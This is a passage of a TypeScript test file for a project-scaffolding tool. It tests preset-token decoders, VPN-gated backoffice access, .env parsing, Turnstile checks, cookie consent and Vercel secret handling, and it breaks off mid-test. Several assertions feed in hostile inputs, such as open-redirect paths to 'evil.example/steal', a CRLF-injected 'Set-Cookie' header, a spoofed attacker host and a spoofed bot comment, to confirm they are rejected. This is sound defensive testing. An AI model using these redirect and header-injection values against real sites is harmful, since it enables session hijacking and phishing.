  const v1Checksum = computeLegacyPresetFnv1aHex8(`eggy1:${v1PayloadB64}`)
  const v1Token = `eggy1_${v1PayloadB64}_${v1Checksum}`
  const v1State = decodeLegacyEggyV1PresetToken(v1Token)
  assert.equal(v1State.architecture, 'backend')
  assert.equal(v1State.deployment.target, 'coolify')
  assert.equal(v1State.deployment.coolifyProvider, 'hetzner')
  assert.equal(decodeEggyCreatePresetToken(v1Token).architecture, 'backend')
  assert.throws(() => decodeLegacyEggyV1PresetToken(`eggy1_${v1PayloadB64}_deadbeef`), /checksum/)

  // 2. Legacy v2 and v3 tokens via decodeEggyCreatePresetToken
  const alpha = '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz'
  const toB62 = (n: bigint, min = 1): string => {
    let x = n, out = ''
    while (x > 0n) { out = alpha[Number(x % 62n)]! + out; x /= 62n }
    return (out || '0').padStart(min, '0')
  }
  const v2Payload = 5n
  const v2Combined = (v2Payload << 16n) | BigInt(computeLegacyPresetFnv1a16(`e2:${v2Payload.toString(36)}`))
  const v2Token = `e${toB62(v2Combined, 10)}`
  const v2State = decodeEggyCreatePresetToken(v2Token)
  assert.equal(v2State.surfaces.backoffice, false)

  // v3 all-default payload: bit0=1 + sentinel bit1=1 => 0b11 = 3n
  const v3Payload = 3n
  const v3Combined = (v3Payload << 12n) | BigInt(computeLegacyPresetFnv1a12(`e3:${v3Payload.toString(36)}`))
  const v3Token = `e${toB62(v3Combined, 6)}`
  const v3State = decodeEggyCreatePresetToken(v3Token)
  assert.equal(v3State.architecture, 'fullstack')
  assert.equal(v3State.surfaces.backoffice, false)
})

test('Release v0.8.0 comprehensive behavioral coverage: vpn-access IPv4/IPv6/OAuth/BGP, full v3 dirtyMask decoder, staff store parser, & test runner', async () => {
  const { mkdtempSync, mkdirSync, symlinkSync, writeFileSync: writeTmp, existsSync: existsTmp, rmSync: rmTmp } =
    await import('node:fs')
  const { tmpdir } = await import('node:os')
  const { pathToFileURL } = await import('node:url')
  const vpnMod = await import('../templates/backoffice/lib/vpn-access.ts')
  const {
    computeLegacyPresetFnv1a12,
    decodeLegacyEggyV1PresetToken,
    decodeLegacyEggyV2OrV3Token,
  } = await import('../src/presets/preset-token-legacy-decoders.ts')
  const { collectConfiguredStaffStoreRelPaths } = await import('../src/backend-preset.ts')

  // 1. Exhaustive vpn-access IPv4/IPv6/CIDR/Proxy/Sync/Async behavioral checks
  assert.equal(vpnMod.normalizeClientIp('[2001:db8::1]:8443'), '2001:db8::1')
  assert.equal(vpnMod.normalizeClientIp('::ffff:192.0.2.10'), '192.0.2.10')
  assert.equal(vpnMod.normalizeClientIp('fe80::1%en0'), 'fe80::1%en0')
  assert.equal(vpnMod.normalizeClientIp('2001:db8::ffff:192.0.2.5'), '2001:db8::ffff:192.0.2.5')
  assert.equal(vpnMod.normalizeClientIp('999.0.0.1'), null)
  assert.equal(vpnMod.normalizeClientIp('2001::db8::1'), null)
  assert.equal(vpnMod.normalizeClientIp(''), null)
  assert.equal(vpnMod.isLoopbackIp('127.0.0.1'), true)
  assert.equal(vpnMod.isLoopbackIp('::1'), true)
  assert.equal(vpnMod.isLoopbackIp('8.8.8.8'), false)
  assert.equal(vpnMod.isValidCidrSpec('10.0.0.0/8'), true)
  assert.equal(vpnMod.isValidCidrSpec('10.0.0.1'), true)
  assert.equal(vpnMod.isValidCidrSpec('10.0.0.0/33'), false)
  assert.equal(vpnMod.isValidCidrSpec('2001:db8::/32'), true)
  assert.equal(vpnMod.isValidCidrSpec('2001:db8::1'), true)
  assert.equal(vpnMod.isValidCidrSpec('2001:db8::/129'), false)
  assert.equal(vpnMod.ipMatchesCidr('10.20.30.40', '0.0.0.0/0'), true)
  assert.equal(vpnMod.ipMatchesCidr('2001:db8::9', '::/0'), true)
  assert.equal(vpnMod.ipMatchesCidr('2001:db8::9', '2001:db8::/32'), true)
  assert.equal(vpnMod.maskBackofficeClientIp('203.0.113.42'), '203.0.113.x')
  assert.equal(vpnMod.maskBackofficeClientIp('2001:db8:85a3::8a2e'), '2001:db8:85a3:xxxx')

  assert.equal(
    vpnMod.extractTrustedBackofficeClientIp({ 'cf-connecting-ip': '198.51.100.7' }, { TRUST_CLOUDFLARE_PROXY: '1' }),
    '198.51.100.7'
  )
  assert.equal(
    vpnMod.extractTrustedBackofficeClientIp({ 'fly-client-ip': ['198.51.100.8'] }, { TRUST_FLY_PROXY: '1' }),
    '198.51.100.8'
  )
  assert.equal(
    vpnMod.extractTrustedBackofficeClientIp({ 'x-real-ip': '198.51.100.9' }, { TRUST_PROXY: '1' }),
    '198.51.100.9'
  )
  assert.equal(
    vpnMod.extractTrustedBackofficeClientIp(
      { 'x-forwarded-for': '203.0.113.1, 203.0.113.2, 203.0.113.3' },
      { TRUST_PROXY: '1', TRUSTED_PROXY_HOPS: '2' }
    ),
    '203.0.113.2'
  )
  assert.equal(
    vpnMod.extractTrustedBackofficeClientIp(
      {
        'cf-connecting-ip': '100.64.0.9',
        'x-real-ip': '100.64.0.8',
        'x-forwarded-for': '203.0.113.1, 203.0.113.44, 198.51.100.10',
      },
      { TRUST_CLOUDFLARE_PROXY: '1', TRUST_PROXY: '1', TRUSTED_PROXY_HOPS: '2' }
    ),
    '203.0.113.44'
  )
  assert.equal(
    vpnMod.evaluateBackofficeVpnAccess(
      { headers: { host: 'localhost' } },
      {
        NODE_ENV: 'production',
        BACKOFFICE_REQUIRE_VPN: '1',
        BACKOFFICE_CHECK_LOCAL_VPN_INTERFACES: '1',
      }
    ).allowed,
    false
  )
  assert.equal(
    vpnMod.evaluateBackofficeVpnAccess(
      { headers: { host: 'localhost.attacker.example' } },
      {
        NODE_ENV: 'development',
        BACKOFFICE_REQUIRE_VPN: '1',
        BACKOFFICE_CHECK_LOCAL_VPN_INTERFACES: '1',
      }
    ).allowed,
    false
  )
  assert.equal(typeof vpnMod.hasActiveLocalVpnTunnelInterface(['10.99.0.0/16']), 'boolean')

  assert.equal(
    vpnMod.evaluateBackofficeVpnAccess({ headers: {} }, { BACKOFFICE_REQUIRE_VPN: '0' }).reason,
    'vpn_disabled'
  )
  assert.equal(
    vpnMod.evaluateBackofficeVpnAccess(
      { headers: { host: 'localhost:3005', 'x-backoffice-vpn-token': 'super-secret-vpn-header-token-32ch' } },
      { BACKOFFICE_REQUIRE_VPN: '1', BACKOFFICE_VPN_HEADER_SECRET: 'super-secret-vpn-header-token-32ch' }
    ).reason,
    'trusted_vpn_header'
  )
  assert.equal(
    vpnMod.evaluateBackofficeVpnAccess({ headers: {} }, { BACKOFFICE_REQUIRE_VPN: '1' }).reason,
    'missing_client_ip'
  )
  assert.equal(
    vpnMod.evaluateBackofficeVpnAccess(
      { headers: { 'x-vercel-forwarded-for': '198.51.100.22' } },
      { VERCEL: '1', BACKOFFICE_REQUIRE_VPN: '1', BACKOFFICE_VPN_ALLOWED_IPS: '198.51.100.22' }
    ).reason,
    'allowed_ip_exact'
  )
  assert.equal(
    vpnMod.evaluateBackofficeVpnAccess(
      { headers: { 'x-vercel-forwarded-for': '198.51.100.22' } },
      { VERCEL: '1', BACKOFFICE_REQUIRE_VPN: '1', BACKOFFICE_VPN_ALLOWED_CIDRS: '198.51.100.0/24' }
    ).reason,
    'allowed_cidr'
  )
  assert.equal(
    vpnMod.evaluateBackofficeVpnAccess(
      { headers: { 'x-vercel-forwarded-for': '203.0.113.5' } },
      { VERCEL: '1', BACKOFFICE_REQUIRE_VPN: '1', BACKOFFICE_VPN_ALLOWED_CIDRS: '198.51.100.0/24' }
    ).reason,
    'public_ip_denied'
  )
  assert.equal(
    vpnMod.evaluateBackofficeVpnAccess(
      { headers: { 'x-vercel-forwarded-for': '100.100.20.5' } },
      { VERCEL: '1', BACKOFFICE_REQUIRE_VPN: '1' }
    ).reason,
    'tailscale_cgnat'
  )
  assert.equal(
    vpnMod.evaluateBackofficeVpnAccess(
      { headers: { 'x-vercel-forwarded-for': 'fd7a:115c:a1e0::7' } },
      { VERCEL: '1', BACKOFFICE_REQUIRE_VPN: '1' }
    ).reason,
    'tailscale_ula'
  )
  assert.equal(
    vpnMod.evaluateBackofficeVpnAccess(
      { headers: { 'x-vercel-forwarded-for': '172.16.5.4' } },
      { VERCEL: '1', BACKOFFICE_REQUIRE_VPN: '1' }
    ).reason,
    'private_vpn_cidr'
  )

  vpnMod.clearTailscaleControlPlaneCacheForTests()
  const oauthEnv = {
    VERCEL: '1',
    BACKOFFICE_REQUIRE_VPN: '1',
    BACKOFFICE_TAILSCALE_ALLOW_PUBLIC_ENDPOINTS: '1',
    BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN: '1',
    BACKOFFICE_TAILSCALE_OAUTH_CLIENT_SECRET: ['tskey', 'client', 'k99abc', 'fixture123'].join('-'),
    BACKOFFICE_TAILSCALE_ALLOWED_TAGS: 'tag:ops',
  }
  const ipv6Verdict = await vpnMod.evaluateBackofficeVpnAccessAsync(
    {
      url: 'https://ops.nova.example/login',
      headers: {
        'x-vercel-forwarded-for': '2606:4700:4700::1111',
        'user-agent': 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5)',
      },
    },
    oauthEnv,
    {
      nowMs: 1_700_000_000_000,
      fetchImpl: (async (url: string | URL) => {
        if (String(url).includes('/oauth/token')) {
          return new Response(JSON.stringify({ access_token: 'ts-oauth-tok', expires_in: 3600 }), { status: 200 })
        }
        return new Response(
          JSON.stringify({
            devices: [
              { authorized: false, connectedToControl: true, tags: ['tag:ops'], os: 'macOS' },
              { authorized: true, isExternal: true, connectedToControl: true, tags: ['tag:ops'], os: 'macOS' },
              {
                authorized: true,
                lastSeen: new Date(1_700_000_000_000 - 10_000).toISOString(),
                tags: ['tag:ops'],
                os: 'darwin',
                clientConnectivity: { endpoints: ['[2606:4700:4701::2222]:41641', '8.8.4.4:41641'] },
              },
            ],
          }),
          { status: 200 }
        )
      }) as typeof fetch,
      resolveTxtImpl: async () => [['13335 | 2606:4700::/32 | US | arin | 2015-01-01']],
    }
  )
  assert.equal(ipv6Verdict.allowed, true)
  assert.equal(ipv6Verdict.reason, 'tailscale_control_plane_cgnat_asn')

  // Cache hit within 4s TTL + exact endpoint match
  const cachedExact = await vpnMod.evaluateBackofficeVpnAccessAsync(
    {
      url: 'https://ops.nova.example/login',
      headers: {
        'x-vercel-forwarded-for': '8.8.4.4',
        'user-agent': 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5)',
      },
    },
    oauthEnv,
    { nowMs: 1_700_000_001_000, fetchImpl: (async () => new Response('{}', { status: 500 })) as typeof fetch }
  )
  assert.equal(cachedExact.allowed, true)
  assert.equal(cachedExact.reason, 'tailscale_control_plane_endpoint')

  // 2. Full 13-bit dirtyMask v3 legacy token decoding + v1 edge cases
  assert.throws(() => decodeLegacyEggyV1PresetToken('not_a_v1_token'), /Invalid Eggy preset token format/)
  const badVerB64 = Buffer.from(JSON.stringify({ v: 99 }), 'utf8').toString('base64url')
  const { computeLegacyPresetFnv1aHex8 } = await import('../src/presets/preset-token-legacy-decoders.ts')
  assert.throws(
    () => decodeLegacyEggyV1PresetToken(`eggy1_${badVerB64}_${computeLegacyPresetFnv1aHex8(`eggy1:${badVerB64}`)}`),
    /Unsupported Eggy preset token version/
  )

  let bitBuf = 0n
  let bitPos = 0n
  const pushBits = (val: number | bigint, width: number): void => {
    const mask = (1n << BigInt(width)) - 1n
    bitBuf |= (BigInt(val) & mask) << bitPos
    bitPos += BigInt(width)
  }
  pushBits(0, 1) // isAllDefault = false
  pushBits(0x1fff, 13) // all 13 dirtyMask bits enabled!
  // bit 0: arch + hasClDiff=1
  pushBits(2, 3) // backend
  pushBits(1, 1) // hasClDiff
  pushBits(0b101100011, 9)
  pushBits(0, 3); pushBits(0, 2); pushBits(0, 2); pushBits(0, 2); pushBits(0, 2)
  pushBits(0b101, 12) // CREATE_PROGRAMMING_LANGUAGES.length = 12
  // bit 1: shadcn + hasPresetDiff=1 (encode '44FiwNyC' -> b44FiwNyC)
  let presetCodeVal = 0n
  for (const ch of '44FiwNyC') {
    presetCodeVal = presetCodeVal * 62n + BigInt('0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz'.indexOf(ch))
  }
  pushBits(1, 1); pushBits(0, 1); pushBits(8, 4); pushBits(presetCodeVal, 62)
  pushBits(0, 2); pushBits(0, 3); pushBits(0b1011, 4)
  // bit 2: deployment (target:2, coolifyProvider:3, dpBits:4)
  pushBits(1, 2); pushBits(1, 3); pushBits(0b0101, 4)
  // bit 3: database (engine:3, prov:4, orm:3, dbBits:2)
  pushBits(0, 3); pushBits(0, 4); pushBits(0, 3); pushBits(3, 2)
  // bit 4: additionalDatabases (count=1:3, engine:3, prov:4, orm:3)
  pushBits(1, 3); pushBits(1, 3); pushBits(3, 4); pushBits(4, 3)
  // bit 5: domainConfig (dmBits:5, stdMask:6)
  pushBits(0b11111, 5); pushBits(0b000101, 6)
  // bit 6: phoneChannels (3)
  pushBits(0b111, 3)
  // bit 7: socialProviders (14)
  pushBits(0b111, 14)
  // bit 8: additionalAuth (4)
  pushBits(0b1111, 4)
  // bit 9: surfaces (6)
  pushBits(0b111111, 6)
  // bit 10: thirdParties (1+1+2+1+2+1+2+2+1+2+2+2+1 = 20 bits)
  pushBits(1, 1); pushBits(1, 1); pushBits(0, 2); pushBits(1, 1); pushBits(0, 2)
  pushBits(1, 1); pushBits(0, 2); pushBits(0, 2); pushBits(1, 1); pushBits(0, 2)
  pushBits(0, 2); pushBits(0, 2); pushBits(1, 1)
  // bit 11: notifications (4 + 2)
  pushBits(0b1111, 4); pushBits(0, 2)
  // bit 12: JSON extension
  const extJson = Buffer.from(
    JSON.stringify({
      langs: ['zig'],
      subs: ['portal'],
      stg: 'stage',
      dev: 'develop',
      api: 'gateway',
      bof: 'ops',
      cfy: 'paas',
      pm: 'custom',
      pc: 'console',
    }),
    'utf8'
  )
  pushBits(extJson.length, 10)
  for (const b of extJson) pushBits(b, 8)
  const v3FullPayload = bitBuf | (1n << bitPos) // sentinel bit
  const v3FullCombined =
    (v3FullPayload << 12n) | BigInt(computeLegacyPresetFnv1a12(`e3:${v3FullPayload.toString(36)}`))
  const mkReader = (withSentinel: bigint) => {
    let msb = 0
    for (let t = withSentinel; t > 1n; t >>= 1n) msb += 1
    let v = msb > 0 ? withSentinel & ((1n << BigInt(msb)) - 1n) : 0n
    let rem = msb
    return {
      read(w: number): number {
        const out = Number(v & ((1n << BigInt(w)) - 1n))
        v >>= BigInt(w); rem -= w
        return out
      },
      readBigInt(w: number): bigint {
        const out = v & ((1n << BigInt(w)) - 1n)
        v >>= BigInt(w); rem -= w
        return out
      },
      readEnum<T>(arr: readonly T[], fb: T): T {
        let bits = 1
        while ((1 << bits) < arr.length) bits += 1
        const idx = this.read(bits)
        return rem >= -bits ? (arr[idx] ?? fb) : fb
      },
    }
  }
  const v3FullState = decodeLegacyEggyV2OrV3Token({
    trimmed: 'eFullV3Token',
    combined: v3FullCombined,
    createReader: mkReader,
  })
  assert.equal(v3FullState.defaultTheme, 'light')
  assert.equal(v3FullState.deployment.target, 'coolify')
  assert.equal(v3FullState.domainConfig.stagingSubdomain, 'stage')
  assert.equal(v3FullState.domainConfig.prodCustomSubdomain, 'console')
  assert.deepEqual(v3FullState.customLayers.customProgrammingLanguages, ['zig'])
  assert.throws(
    () => decodeLegacyEggyV2OrV3Token({ trimmed: 'eBad', combined: 12345n, createReader: mkReader }),
    /checksum/
  )

  // 3. Staff store parser single-quote, unquoted comment, backtick, newline escape, and symlink rejection
  const tmpStaff = mkdtempSync(join(tmpdir(), 'eggy-staff-cov-'))
  try {
    writeTmp(join(tmpStaff, '.env'), "BACKOFFICE_STAFF_STORE_PATH='var/staff.json' # comment\n", 'utf8')
    writeTmp(join(tmpStaff, '.env.local'), 'BACKOFFICE_STAFF_STORE_PATH=var/staff2.json # comment\n', 'utf8')
    assert.deepEqual(collectConfiguredStaffStoreRelPaths(tmpStaff, { BACKOFFICE_STAFF_STORE_PATH: 'var/s\\$3.json' }).sort(), [
      'var/s$3.json',
      'var/s/$3.json',
      'var/staff.json',
      'var/staff2.json',
    ])
    writeTmp(join(tmpStaff, '.env'), 'BACKOFFICE_STAFF_STORE_PATH=`bad.json`\n', 'utf8')
    assert.throws(() => collectConfiguredStaffStoreRelPaths(tmpStaff, {}), /single-line/)
    writeTmp(join(tmpStaff, '.env'), 'BACKOFFICE_STAFF_STORE_PATH="bad\\nline.json"\n', 'utf8')
    assert.throws(() => collectConfiguredStaffStoreRelPaths(tmpStaff, {}), /newline escape/)
    rmTmp(join(tmpStaff, '.env'), { force: true })
    symlinkSync(join(tmpStaff, '.env.local'), join(tmpStaff, '.env'))
    assert.throws(() => collectConfiguredStaffStoreRelPaths(tmpStaff, {}), /non-symlink/)
  } finally {
    rmTmp(tmpStaff, { recursive: true, force: true })
  }

  // 4. scripts/run-compiled-tests.mjs behavioral coverage (parseRunnerOptions, pruneStaleCompiledTestArtifacts, runCompiledTests)
  const runnerMod = (await import(pathToFileURL(join(process.cwd(), 'scripts', 'run-compiled-tests.mjs')).href)) as {
    parseRunnerOptions: (argv: string[]) => { project: string; emitOverride: boolean; clean: boolean; defaults: string[] }
    pruneStaleCompiledTestArtifacts: (outDirFull: string, pkgDir: string) => void
    cleanOwnedTestBuildDir: (outDirFull: string) => void
    runCompiledTests: (opts: { cwd: string; argv: string[]; runExec: (...args: unknown[]) => void }) => void
  }
  const parsedOpts = runnerMod.parseRunnerOptions([
    '--project',
    'tsconfig.test.json',
    '--emit-override',
    '--clean',
    '--default',
    '.test-build/test/*.test.js',
    '--',
    'ignored',
  ])
  assert.equal(parsedOpts.clean, true)
  assert.equal(parsedOpts.emitOverride, true)

  const tmpRunner = mkdtempSync(join(process.cwd(), '.tmp-runner-cov-'))
  try {
    mkdirSync(join(tmpRunner, 'src'), { recursive: true })
    writeTmp(join(tmpRunner, 'src', 'keep.ts'), 'export const x = 1\n', 'utf8')
    const outDir = join(tmpRunner, '.test-build')
    mkdirSync(join(outDir, 'src'), { recursive: true })
    mkdirSync(join(outDir, 'orphan-dir'), { recursive: true })
    writeTmp(join(outDir, 'tsconfig.tsbuildinfo'), '{}', 'utf8')
    writeTmp(join(outDir, 'src', 'keep.js'), 'export const x = 1\n', 'utf8')
    writeTmp(join(outDir, 'src', 'stale.js'), 'export const y = 2\n', 'utf8')
    writeTmp(join(outDir, 'orphan-dir', 'gone.js'), '', 'utf8')

    runnerMod.pruneStaleCompiledTestArtifacts(outDir, tmpRunner)
    assert.equal(existsTmp(join(outDir, 'src', 'keep.js')), true)
    assert.equal(existsTmp(join(outDir, 'tsconfig.tsbuildinfo')), true)
    assert.equal(existsTmp(join(outDir, 'src', 'stale.js')), false)
    assert.equal(existsTmp(join(outDir, 'orphan-dir')), false)

    const execCalls: unknown[][] = []
    runnerMod.runCompiledTests({
      cwd: tmpRunner,
      argv: [
        '--default',
        '.test-build/test/*.test.js',
        '--test-reporter=lcov',
        '--test-reporter-destination',
        'coverage/sub/lcov.info',
      ],
      runExec: (...callArgs: unknown[]) => {
        execCalls.push(callArgs)
      },
    })
    assert.equal(execCalls.length, 2)
    assert.equal(existsTmp(join(tmpRunner, 'coverage', 'sub')), true)
    runnerMod.cleanOwnedTestBuildDir(outDir)
    assert.equal(existsTmp(outDir), false)
  } finally {
    rmTmp(tmpRunner, { recursive: true, force: true })
  }
})

test('Turnstile empty-action fail-closed, Planet49 + Sec-GPC cookie defaults, bot-login comment guard, and truthful Backoffice privacy disclosure', async () => {
  const { mkdtempSync, rmSync, writeFileSync, readFileSync } = await import('node:fs')
  const { join } = await import('node:path')
  const { tmpdir } = await import('node:os')
  const { pathToFileURL } = await import('node:url')
  const { buildIntegrationsBlueprintTs } = await import('../src/blueprints/integrations-runtime.ts')
  const { buildFullstackUiBlocksTsx } = await import('../src/blueprints/fullstack-ui-blocks.ts')
  const { createDefaultUserConfiguration } = await import('../src/scaffolding.ts')
  const { createGitopsGitHubClient } = await import('../src/github-client.ts')

  const tmpDir = mkdtempSync(join(tmpdir(), 'eggy-core-12a-'))
  const origFetch = globalThis.fetch
  try {
    const bpPath = join(tmpDir, 'integrations-bp.mts')
    writeFileSync(bpPath, buildIntegrationsBlueprintTs(), 'utf8')
    const bpMod = (await import(pathToFileURL(bpPath).href)) as {
      verifyTurnstileChallenge: (
        token: string | null | undefined,
        remoteIp?: string,
        expectedAction?: string,
        env?: NodeJS.ProcessEnv
      ) => Promise<boolean>
      createCookieConsentPreferences: (input?: {
        preferences?: boolean
        analytics?: boolean
        gpc?: boolean
        headers?: Record<string, string | undefined> | null
      }) => { preferences: boolean; analytics: boolean }
      isGlobalPrivacyControlEnabled: (headers?: Record<string, string | undefined> | null) => boolean
    }

    const defaultConsent = bpMod.createCookieConsentPreferences()
    assert.equal(defaultConsent.preferences, false)
    assert.equal(defaultConsent.analytics, false)
    assert.equal(bpMod.isGlobalPrivacyControlEnabled({ 'Sec-GPC': '1' }), true)
    const gpcForced = bpMod.createCookieConsentPreferences({
      preferences: true,
      analytics: true,
      headers: { 'Sec-GPC': '1' },
    })
    assert.equal(gpcForced.preferences, true)
    assert.equal(gpcForced.analytics, false)

    globalThis.fetch = (async () =>
      new Response(JSON.stringify({ success: true }), {
        status: 200,
        headers: { 'content-type': 'application/json' },
      })) as typeof fetch
    const missingActionVerdict = await bpMod.verifyTurnstileChallenge('tok_123', undefined, 'login', {
      NODE_ENV: 'production',
      TURNSTILE_SECRET_KEY: 'secret_key_for_unit_test',
    })
    assert.equal(missingActionVerdict, false)

    globalThis.fetch = (async () =>
      new Response(JSON.stringify({ success: true, action: 'login' }), {
        status: 200,
        headers: { 'content-type': 'application/json' },
      })) as typeof fetch
    const matchingActionVerdict = await bpMod.verifyTurnstileChallenge('tok_123', undefined, 'login', {
      NODE_ENV: 'production',
      TURNSTILE_SECRET_KEY: 'secret_key_for_unit_test',
    })
    assert.equal(matchingActionVerdict, true)

    globalThis.fetch = (async () =>
      new Response(
        JSON.stringify([
          { id: 51, user: { type: 'Bot', login: '' }, body: '<!-- eggy-gitops:pr-check -->\nspoof' },
          { id: 52, user: { type: 'Bot', login: 'eggyshbot[bot]' }, body: '<!-- eggy-gitops:pr-check -->\nvalid' },
        ]),
        { status: 200, headers: { 'content-type': 'application/json' } }
      )) as typeof fetch
    const gh = createGitopsGitHubClient({ token: 'ghs_test', repository: 'acme/demo' })
    const foundComment = await gh.findCommentWithMarker(1, '<!-- eggy-gitops:pr-check -->')
    assert.equal(foundComment?.id, 52)
  } finally {
    globalThis.fetch = origFetch
    rmSync(tmpDir, { recursive: true, force: true })
  }

  const defaultCfg = createDefaultUserConfiguration('fullstack')
  const cookieUiSrc = buildFullstackUiBlocksTsx({
    repoName: 'acme-web',
    owner: 'acme',
    mainBranch: 'main',
    devBranch: 'dev',
    projectType: 'fullstack',
    hasShadcn: true,
    hasNextJs: true,
    hasBackend: true,
    auth: defaultCfg.auth!,
    email: defaultCfg.email!,
    monitoring: defaultCfg.monitoring!,
    stack: defaultCfg.stack!,
  })
  assert.match(cookieUiSrc, /isBrowserGlobalPrivacyControlEnabled/)
  assert.match(cookieUiSrc, /Sec-GPC Honored/)

  const boPrivacySrc = readFileSync(
    join(process.cwd(), 'templates', 'backoffice', 'app', 'privacy', 'page.tsx'),
    'utf8'
  )
  assert.doesNotMatch(boPrivacySrc, /ISO country continuity/)
  assert.match(boPrivacySrc, /BGP ASN continuity/)
  assert.match(boPrivacySrc, /Meta WhatsApp Cloud API, Telegram Bot\/Gateway API, or SMS providers/)
})

test('Micro-PR 12B: sanitizeRelativeCallbackPath, non-destructive in-place PATCH on Vercel env conflict, and production-only secret isolation in provision-backoffice.mjs', async () => {
  const { createServer } = await import('node:http')
  const { execFile } = await import('node:child_process')
  const { promisify } = await import('node:util')
  const { mkdtempSync, mkdirSync, rmSync, writeFileSync } = await import('node:fs')
  const { join } = await import('node:path')
  const { tmpdir } = await import('node:os')
  const execFileAsync = promisify(execFile)
  const { sanitizeRelativeCallbackPath } = await import('../templates/backoffice/lib/site-config.ts')
  const { upsertVercelEnvVarPrivate } = await import('../src/blueprints/secret-env-policy.ts')
  const { buildBackofficeProvisionScriptMjs } = await import('../src/blueprints/backoffice-scaffold.ts')

  assert.equal(sanitizeRelativeCallbackPath('/dashboard?tab=staff'), '/dashboard?tab=staff')
  assert.equal(sanitizeRelativeCallbackPath('//evil.example/steal'), '/')
  assert.equal(sanitizeRelativeCallbackPath('/\\evil.example/steal'), '/')
  assert.equal(sanitizeRelativeCallbackPath('https://evil.example'), '/')
  assert.equal(sanitizeRelativeCallbackPath('/ok\r\nSet-Cookie: bad=1'), '/')

  // [S-04] Non-destructive in-place PATCH when reconcileExisting upgrades plain -> sensitive on exact target group
  const preReconcileCalls: Array<{ method: string; url: string; body?: string }> = []
  const inPlaceUpgrade = await upsertVercelEnvVarPrivate({
    apiBase: 'http://127.0.0.1:4322',
    token: 'tok_test',
    projectRef: 'prj_demo',
    key: 'WEBHOOK_SIGNING_SECRET',
    value: 'super-secret-value-1234',
    targets: ['production'],
    reconcileExisting: true,
    fetchFn: (async (input, init) => {
      const method = (init?.method ?? 'GET').toUpperCase()
      preReconcileCalls.push({
        method,
        url: String(input),
        body: typeof init?.body === 'string' ? init.body : undefined,
      })
      if (method === 'GET') {
        return new Response(
          JSON.stringify({
            envs: [{ id: 'env_exact_1', key: 'WEBHOOK_SIGNING_SECRET', type: 'plain', target: ['production'] }],
          }),
          { status: 200, headers: { 'content-type': 'application/json' } }
        )
      }
      if (method === 'PATCH') {
        return new Response(JSON.stringify({ id: 'env_exact_1' }), {
          status: 200,
          headers: { 'content-type': 'application/json' },
        })
      }
      return new Response('{}', { status: 500 })
    }) as typeof fetch,
  })
  assert.equal(inPlaceUpgrade.ok, true)
  assert.equal(preReconcileCalls.some((c) => c.method === 'DELETE'), false)
  assert.equal(preReconcileCalls.some((c) => c.method === 'POST'), false)
  const patchCall = preReconcileCalls.find((c) => c.method === 'PATCH')
  assert.ok(patchCall && patchCall.url.endsWith('/env/env_exact_1'))
  assert.deepEqual(JSON.parse(patchCall.body || '{}'), {
    value: 'super-secret-value-1234',
    type: 'sensitive',
    target: ['production'],
  })

  // [S-04] Non-destructive in-place PATCH when POST returns HTTP 200 with body.failed ENV_CONFLICT under reconcileExisting
  const postConflictCalls: Array<{ method: string; url: string }> = []
  let getCount = 0
  const bodyConflictUpgrade = await upsertVercelEnvVarPrivate({
    apiBase: 'http://127.0.0.1:4323',
    token: 'tok_test',
    projectRef: 'prj_demo',
    key: 'WEBHOOK_SIGNING_SECRET',
    value: 'super-secret-value-5678',
    targets: ['production'],
    reconcileExisting: true,
    fetchFn: (async (input, init) => {
      const method = (init?.method ?? 'GET').toUpperCase()
      postConflictCalls.push({ method, url: String(input) })
      if (method === 'GET') {
        getCount += 1
        return new Response(
          JSON.stringify({
            envs:
              getCount === 1
                ? []
                : [{ id: 'env_race_1', key: 'WEBHOOK_SIGNING_SECRET', type: 'plain', target: ['production'] }],
          }),
          { status: 200, headers: { 'content-type': 'application/json' } }
        )
      }
      if (method === 'POST') {
        return new Response(
          JSON.stringify({
            created: [],
            failed: [{ error: { code: 'ENV_CONFLICT', message: 'Conflict' } }],
          }),
          { status: 200, headers: { 'content-type': 'application/json' } }
        )
      }
      if (method === 'PATCH') {
        return new Response(JSON.stringify({ id: 'env_race_1' }), {
          status: 200,
          headers: { 'content-type': 'application/json' },
        })
      }
      return new Response('{}', { status: 500 })
    }) as typeof fetch,
  })
  assert.equal(bodyConflictUpgrade.ok, true)
  assert.equal(postConflictCalls.some((c) => c.method === 'DELETE'), false)
  assert.ok(postConflictCalls.some((c) => c.method === 'PATCH' && c.url.endsWith('/env/env_race_1')))

  // [S-03] provision-backoffice.mjs isolates owner/VPN secrets to ['production'] and skips loopback .env.local URL in production mode
  const tmpDir = mkdtempSync(join(tmpdir(), 'eggy-prov-12b-'))
  try {
    mkdirSync(join(tmpDir, 'scripts'), { recursive: true })
    const provPath = join(tmpDir, 'scripts', 'provision-backoffice.mjs')
    writeFileSync(
      provPath,
      buildBackofficeProvisionScriptMjs({
        brandName: 'Acme',
        repoName: 'acme-ops',
        backofficeOrigin: 'https://ops.acme.example',
      }),
      'utf8'
    )
    writeFileSync(
      join(tmpDir, '.env.local'),
      'NEXT_PUBLIC_BACKOFFICE_URL=http://localhost:3005\n',
      'utf8'
    )
    const prodOut = await execFileAsync(
      process.execPath,
      [provPath, '--production', '--no-vercel', '--no-bootstrap-owner', '--email', 'owner@acme.example', '--json'],
      {
        cwd: tmpDir,
        encoding: 'utf8',
        env: {
          ...process.env,
          BACKOFFICE_OWNER_PASSWORD_HASH: 'scrypt$16384$8$1$salthex$hashhex',
          UPSTASH_REDIS_REST_URL: '',
          UPSTASH_REDIS_REST_TOKEN: '',
        },
      }
    )
    const summary = JSON.parse(prodOut.stdout) as { ok: boolean; backofficeUrl: string }
    assert.equal(summary.ok, true)
    assert.equal(summary.backofficeUrl, 'https://ops.acme.example')
    void createServer
  } finally {
    rmSync(tmpDir, { recursive: true, force: true })
  }
})

test('Micro-PR 13A1: popular multi-reviewer configs, preset-token reviewerProvider round-trip, and 10-bit payload overflow guard', async () => {
  const { DEFAULT_COMMIT_AI_MODELS, REVIEWER_PROVIDERS, resolveReviewerGitHubAppSlug, resolveReviewerProviderFromInput, validateReviewerFeatureConfiguration } =
    await import('../src/features-preset.ts')
  const { createDefaultEggyCreatePresetState, getRegisteredEggyPresetTokenPayload } = await import('../src/presets/index.ts')

  assert.deepEqual(REVIEWER_PROVIDERS, ['coderabbit', 'greptile', 'cursor', 'copilot', 'gemini', 'claude', 'none'])
